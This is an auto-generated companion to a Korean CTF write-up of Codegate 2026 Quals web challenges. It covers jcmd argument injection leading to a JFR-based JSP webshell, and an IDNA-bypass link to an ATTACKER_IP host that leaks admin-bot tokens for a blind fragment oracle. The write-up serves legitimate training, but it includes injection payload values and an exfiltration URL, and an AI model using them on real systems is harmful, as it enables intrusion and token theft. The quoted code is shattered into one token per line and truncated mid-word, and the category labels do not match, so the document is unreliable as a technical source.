# Codegate CTF 2026 Quals

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3F62ADD6E68279EA`
> Repository: url/jiniljeil-github-io-d110e9ec91
> Original path: https://jiniljeil.github.io/ctf/2026/03/28/Codegate-CTF-2026-Quals.html
> Source: https://jiniljeil.github.io/ctf/2026/03/28/Codegate-CTF-2026-Quals.html
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Codegate CTF 2026 Quals.html
**Difficulty:** 

## Description

RubiyaLab Expeditions 팀으로 Codegate CTF에 참여하였습니다. 저희 팀은 웹 5문제 중 5문제를 모두 해결하였고, 각 문제에 대한 Write-Up을 작성하였습니다.

## Concept

RubiyaLab Expeditions 팀으로 Codegate CTF에 참여하였습니다. 저희 팀은 웹 5문제 중 5문제를 모두 해결하였고, 각 문제에 대한 Write-Up을 작성하였습니다.

## Objective

Reproduce the documented solution for Codegate CTF 2026 Quals and recover the flag.

## Prerequisites

- Install: pip install fonttools flask requests

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Command Injection in StatusServlet
- 1. Command Injection in StatusServlet (command 2)
- 2. JFR을 이용한 임의 파일 쓰기
- 3. JFR 레코딩에 JSP 코드 삽입

## Tools

python, strings, file, openssl, docker

## Phases

### exploitation: 1. Command Injection in StatusServlet

/api/status 엔드포인트를 처리하는 StatusServlet에서 pid 파라미터를 jcmd 명령어에 그대로 포함합니다. InputValidator를 통해 Bash 메타 문자를 필터링하고 있지만, 스페이스(whitespace)를 허용하고 있습니다. Runtime.getRuntime().exec(cmd)는 문자열을 공백 기준으로 분리하여 실행하므로, pid 값에 스페이스를 포함시키면 jcmd에 추가로 명령어를 삽입할 수 있습니다. pid=1 JFR.start filename=/tmp/test.jfr 파라미터 값 전달 시, 실제 실행되는 명령은 다음과 같습니다.

```python
// StatusServlet.java

public
 
class
 
StatusServlet
 
extends
 
HttpServlet
 
{

    
@Override

    
protected
 
void
 
doGet
(
HttpServletRequest
 
req
,
 
HttpServletResponse
 
resp
)

            
throws
 
ServletException
,
 
IOException
 
{

        
if
 
(
InputValidator
.
hasUnsafeParams
(
req
))
 
{

            
resp
.
sendError
(
500
);

            
return
;

        
}

        
String
 
pid
 
=
 
req
.
getParameter
(
"pid"
);

        
if
 
(
pid
 
==
 
null
 
||
 
pid
.
isEmpty
())
 
{

            
resp
.
sendError
(
500
);

            
return
;

        
}

        
String
 
cmd
 
=
 
"jcmd "
 
+
 
pid
 
+
 
" VM.version"
;

        
Process
 
p
 
=
 
Runtime
.
getRuntime
().
exec
(
cmd
);

        
// ...

    
}

}
```

**Expected:** jcmd 1 JFR.start 
filename
=
/tmp/test.jfr VM.version

### exploitation: 1. Command Injection in StatusServlet (command 2)

/api/status 엔드포인트를 처리하는 StatusServlet에서 pid 파라미터를 jcmd 명령어에 그대로 포함합니다. InputValidator를 통해 Bash 메타 문자를 필터링하고 있지만, 스페이스(whitespace)를 허용하고 있습니다. Runtime.getRuntime().exec(cmd)는 문자열을 공백 기준으로 분리하여 실행하므로, pid 값에 스페이스를 포함시키면 jcmd에 추가로 명령어를 삽입할 수 있습니다. pid=1 JFR.start filename=/tmp/test.jfr 파라미터 값 전달 시, 실제 실행되는 명령은 다음과 같습니다.

```python
// InputValidator.java

public
 
class
 
InputValidator
 
{

    
private
 
static
 
final
 
String
 
BASH_SPECIAL
 
=
 
";|&$`\\!(){}[]<>*?~^'\""
;

    
public
 
static
 
boolean
 
containsBashSpecial
(
String
 
value
)
 
{

        
for
 
(
int
 
i
 
=
 
0
;
 
i
 
=
 
0
)
 
return
 
true
;

        
}

        
return
 
false
;

    
}

    
public
 
static
 
boolean
 
hasUnsafeParams
(
HttpServletRequest
 
req
)
 
{

        
Enumeration

 
paramNames
 
=
 
req
.
getParameterNames
();

        
while
 
(
paramNames
.
hasMoreElements
())
 
{

            
String
 
value
 
=
 
req
.
getParameter
(
paramNames
.
nextElement
());

            
if
 
(
value
 
!=
 
null
 
&&
 
containsBashSpecial
(
value
))
 
return
 
true
;

        
}

        
return
 
false
;

    
}

}
```

**Expected:** jcmd 1 JFR.start 
filename
=
/tmp/test.jfr VM.version

### analysis: 2. JFR을 이용한 임의 파일 쓰기

JFR(Java Flight Recorder)의 JFR.start 서브커맨드는 filename 옵션으로 레코딩 파일의 저장 경로를 지정할 수 있습니다. Dockerfile을 확인하면, /WEB-INF/views/ 디렉토리에 쓰기 권한이 부여되어 있었습니다. 따라서, filename을 /usr/local/tomcat/webapps/ROOT/WEB-INF/views/.jsp로 지정하면 JFR 레코딩 파일을 JSP 파일로 저장할 수 있습니다.

**Expected:** RUN 
useradd 
-r
 
-s
 /usr/sbin/nologin ctf 
\

    
&&
 
chmod 
1777 work temp logs webapps/ROOT/WEB-INF/views

USER
 ctf

### analysis: 3. JFR 레코딩에 JSP 코드 삽입

JFR 레코딩에 exceptions=all 옵션을 추가하면, 레코딩 중 발생하는 모든 예외 정보가 JFR 파일에 기록됩니다. 존재하지 않는 경로로 요청을 보내면 404 예외가 발생하며, 요청 경로가 에러 메시지에 포함됩니다. 위 경로로 요청을 보내면 404 에러가 발생하고, 에러 메시지에 JSP 코드가 포함된 채로 JFR 파일에 기록됩니다.

**Expected:** .jsp

### analysis: 4. UrlFilenameViewController를 통한 JSP 실행

dispatcher-servlet.xml에 UrlFilenameViewController가 / 패턴으로 매핑되어 있었고, InternalResourceViewResolver가 /WEB-INF/views/ prefix와 .jsp suffix로 설정되어 있었습니다. 또한, web.xml에서 *.jsp 요청이 dispatcher 서블릿으로, /WEB-INF/views/* 경로는 JSP 엔진으로 매핑되어 있었습니다. 따라서, /.jsp로 요청을 보내면 UrlFilenameViewController가 이를 /WEB-INF/views/.jsp 뷰로 해석하고, JSP 엔진이 해당 파일을 실행합니다. JFR 파일에 포함된 JSP 코드가 실행되어 /readflag 바이너리의 출력(플래그)을 응답에 포함시킵니다.

**Expected:** urlFilenameController

        

    

...

    

dispatcher

    

*.jsp

    

jsp

    

/WEB-INF/views/*

### analysis: 1. Workspace Context와 4-gram Archive

db/seed.sh에서 플래그가 포함된 workspace context를 생성합니다. 이 문자열은 workspace.NewArchive()에서 4글자 sliding window로 분해되어 fragment set으로 저장됩니다. /mail/queue/assets/{resumeRef}/{slot}.js 엔드포인트가 HasFragment(query)의 결과에 따라 200/404를 반환하므로, 이를 blind oracle로 활용할 수 있습니다. oracle을 사용하려면 유효한 resumeRef(wid)와 visitToken(rv)이 필요합니다. 이는 admin-bot이 workspace를 방문할 때 발급됩니다.

**Expected:** WORKSPACE_CONTEXT
=
"analyst handoff export <REDACTED_FLAG>"

printf
 
'%s\n'
 
"
${
WORKSPACE_CONTEXT
}
"
 
>
 
"
${
WORKSPACE_CONTEXT_FILE
}
"
...
// internal/workspace/archive.go

const
 
archiveWindowSize
 
=
 
4

func
 
NewArchive
(
raw
 
string
)
 
Archive
 
{

    
normalized
 
:=
 
NormalizeQuery
(
raw
)

    
out
 
:=
 
Archive
{
normalized
:
 
normalized
,
 
fragments
:
 
map
[
string
]
struct
{}{}}

    
for
 
start
 
:=
 
0
;
 
start
+
archiveWindowSize
 
<=
 
len
(
normalized
);
 
start
++
 
{

        
fragment
 
:=
 
NormalizeQuery
(
normalized
[
start
 
:
 
start
+
archiveWindowSize
])

        
out
.
fragments
[
fragment
]
 
=
 
struct
{}{}

    
}

    
return
 
out

}

  

func
 
(
a
 
Archive
)
 
HasFragment
(
query
 
string
)
 
bool
 
{

    
query
 
=
 
NormalizeQuery
(
query
)

    
if
 
len
(
query
)
 
!=
 
archiveWindowSize
 
{

        
return
 
false

    
}

    
_
,
 
ok
 
:=
 
a
.
fragments
[
query
]

    
return
 
ok

}
...
// cmd/api/main.go - handleQueueAsset

func
 
(
s
 
*
server
)
 
handleQueueAsset
(
w
 
http
.
ResponseWriter
,
 
r
 
*
http
.
Request
)
 
{

    
resumeRef
 
:=
 
workspace
.
NormalizeRef
(
chi
.
URLParam
(
r
,
 
"resumeRe

### exploitation: 2. IDNA Bypass를 통한 Review Link 조작

review link의 authority 검증은 canonicalizeEdgeAuthority()에서 수행됩니다. 핵심은 。(U+3002, Ideographic Full Stop)가 .으로 치환된다는 점입니다. 다음 URL을 구성하면: Edge reference 검증 시: %E3%80%82가 URL-unescape되어 。가 되고, .으로 치환되면 brief.relaydesk.local.[::ffff:...] → [ 앞에서 잘려 authority가 brief.relaydesk.local이 됩니다. 즉, ReferencePortalHost()의 기대값과 일치하므로 검증을 통과합니다. Delivery reference 검증 시 (url.Parse 사용): Go 표준 라이브러리는 %E3%80%82를 도메인의 일부로 해석하여 전혀 다른 authority를 반환합니다. edgeRef.Authority != deliveryRef.Authority 조건도 만족합니다. 실제 브라우저 동작: Chro

**Expected:** // internal/handoff/handoff.go

func
 
canonicalizeEdgeAuthority
(
raw
 
string
)
 
(
string
,
 
bool
)
 
{

    
raw
 
=
 
strings
.
TrimSpace
(
raw
)

    
if
 
i
 
:=
 
strings
.
LastIndex
(
raw
,
 
"@"
);
 
i
 
>=
 
0
 
{

        
raw
 
=
 
raw
[
i
+
1
:
]

    
}

    
decoded
 
:=
 
collapseEscapedHost
(
raw
)

    
usedDecode
 
:=
 
decoded
 
!=
 
raw

    
raw
 
=
 
strings
.
NewReplacer
(
"。"
,
 
"."
,
 
"．"
,
 
"."
,
 
"｡"
,
 
"."
)
.
Replace
(
decoded
)

    
usedCompatDot
 
:=
 
raw
 
!=
 
decoded

    
compat
 
:=
 
false

    
if
 
i
 
:=
 
strings
.
IndexByte
(
raw
,
 
'['
);
 
i
 
>=
 
0
 
{

        
if
 
usedDecode
 
&&
 
usedCompatDot
 
&&
 
i
 
>
 
0
 
&&
 
raw
[
i
-
1
]
 
==
 
'.'
 
{

            
raw
 
=
 
raw
[
:
i
]
  
// ← IPv6 bracket 이전까지만 authority로 사용

            
compat
 
=
 
true

        
}

    
}

    
if
 
i
 
:=
 
strings
.
IndexByte
(
raw
,
 
':'
);
 
i
 
>=
 
0
 
{

        
raw
 
=
 
raw
[
:
i
]
  
// port 제거

    
}

    
// IDNA 정규화 후 반환

   
...
http://brief.relaydesk.local%E3%80%82[::ffff:ATTACKER_IP]:PORT/notes/TASK_ID

### analysis: 3. CSP frame-src Wildcard

Renderer의 CSP에서 frame-src는 portal origin의 port가 있으면 scheme://*:port로 설정됩니다. portal origin에 port가 존재할 경우, CSP가 모든 호스트의 iframe을 허용하게 됩니다.

**Expected:** // cmd/renderer/main.go

func
 
rendererCSP
(
nonce
,
 
portalOrigin
 
string
)
 
string
 
{

	
frameSrc
 
:=
 
"frame-src 'none'; child-src 'none'"

	
if
 
portalOrigin
 
!=
 
""
 
{

		
frameSrc
 
=
 
"frame-src "
 
+
 
frameSourceForPortal
(
portalOrigin
)
 
+
 
"; child-src "
 
+
 
frameSourceForPortal
(
portalOrigin
)

	
}

	
return
 
"default-src 'none'; script-src 'nonce-"
 
+
 
nonce
 
+
 
"'; img-src 'self'; connect-src 'self'; "
 
+

		
frameSrc
 
+
 
"; worker-src 'none'; object-src 'none'; form-action 'none'; base-uri 'none'"

}

func
 
frameSourceForPortal
(
portalOrigin
 
string
)
 
string
 
{

    
parsed
,
 
err
 
:=
 
url
.
Parse
(
portalOrigin
)

    
if
 
err
 
!=
 
nil
 
{

        
return
 
"'none'"

    
}

    
scheme
 
:=
 
parsed
.
Scheme

    
if
 
port
 
:=
 
parsed
.
Port
();
 
port
 
!=
 
""
 
{

        
return
 
scheme
 
+
 
"://*:"
 
+
 
port
  
// ← 모든 호스트 허용

    
}

    
return
 
scheme
 
+
 
":"

}

### analysis: 4. Renderer의 Iframe 생성 조건

조건을 만족시키려면 ticket의 HTML body에 다음 구조의 action card를 삽입해야 합니다: 이 HTML은 continuation.ExtractActionCard()에 의해 파싱되어 automation_context로 저장됩니다.

**Expected:** // cmd/renderer/main.go - mailTemplate

if
 
(

  
messageState
 
&&

  
messageState
.
link
 
&&

  
messageState
.
portal_origin
 
&&

  
messageState
.
mode
 
===
 
'
inline
'
 
&&

  
messageState
.
thread_id
 
===
 
expectedThreadKey
 
&&

  
messageState
.
resume_path
 
&&

  
hasRequiredTags
(
messageState
)

)
 
{

  
reviewFrame
 
=
 
document
.
createElement
(
'
iframe
'
);

  
reviewFrame
.
src
 
=
 
String
(
messageState
.
link
);

  
// ...

}
...

  

x

...
// internal/continuation/continuation.go

func
 
isReferenceContainer
(
tag
 
string
,
 
attrs
 
map
[
string
]
string
)
 
bool
 
{

    
if
 
tag
 
!=
 
"section"
 
&&
 
tag
 
!=
 
"div"
 
&&
 
tag
 
!=
 
"article"
 
{

		
return
 
false

	
}

	
layout
 
:=
 
strings
.
ToLower
(
strings
.
TrimSpace
(
firstAttr
(
attrs
,
 
"data-layout"
,
 
"data-template"
)))

	
if
 
layout
 
==
 
"compact"
 
||
 
layout
 
==
 
"summary"
 
||
 
layout
 
==
 
"digest"
 
{

		
return
 
true

	
}

    
className
 
:=
 
attrVa

### analysis: 5. Admin-Bot 동작 흐름

Bot이 /mail/view/{id}를 방문하면: 1. API가 Renderer iframe을 포함한 페이지 반환 2. Renderer가 review link를 iframe으로 로드 (공격자 서버) 3. 공격자 서버가 relaydesk:resume-ready postMessage 전송 4. Renderer가 relaydesk:open-linked-workspace postMessage를 parent로 전송 5. Parent가 /mail/open/{messageID}?sig=...을 호출하여 workspace URL 획득 6. Bot이 workspace URL로 네비게이션 → URL에 wid와 rv 파라미터 포함 7. 공격자 서버가 wid/rv를 수신하여 oracle query 수행

**Expected:** // admin-bot/bot.mjs

async
 
function
 
reviewInboxItem
(
browser
,
 
inboxID
)
 
{

  
// ...

  
await
 
mailPage
.
goto
(
`
${
APP
}
/mail/view/
${
inboxID
}
`
,
 
{
 
waitUntil
:
 
'
domcontentloaded
'
 
});

  
const
 
navigatedAway
 
=
 
await
 
mailPage
.
waitForURL
(

    
(
url
)
 
=>
 
!
url
.
pathname
.
startsWith
(
'
/mail/view/
'
),

    
{
 
timeout
:
 
NAVIGATION_TIMEOUT_MS
 
}

  
).
then
(()
 
=>
 
true
).
catch
(()
 
=>
 
false
);

  
// ...

}

### analysis: Seed Ticket 생성

handoff+digest+managed 프로필로 workspace 기능을 활성화하는 seed ticket을 생성합니다. ticket이 awaiting_reply 상태가 될 때까지 polling합니다.

**Expected:** PROFILE
 
=
 
{

    
"workspace"
:
 
{
"locale"
:
 
"digest"
,
 
"segment"
:
 
"managed"
},

    
"channels"
:
 
[{
"kind"
:
 
"mail"
,
 
"target"
:
 
"case-notes@relaydesk.local"
,
 
"label"
:
 
"thread"
}],

}

### analysis: Followup Ticket으로 Oracle Probe 전송

각 4-gram fragment마다 followup ticket을 생성합니다. HTML body에 IDNA bypass review link를 포함시킵니다.

**Expected:** link
 
=
 
f
"http://brief.relaydesk.local%E3%80%82[
{
MAPPED_IP
}
]:
{
PUBLIC_PORT
}
/notes/
{
tid
}
"

html
 
=
 
(

    
f
''

    
f
'x'

    
f
''

)

## Source

- Repository: `url/jiniljeil-github-io-d110e9ec91`
- Path: `https://jiniljeil.github.io/ctf/2026/03/28/Codegate-CTF-2026-Quals.html`
- Commit: ``
- URL: https://jiniljeil.github.io/ctf/2026/03/28/Codegate-CTF-2026-Quals.html

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
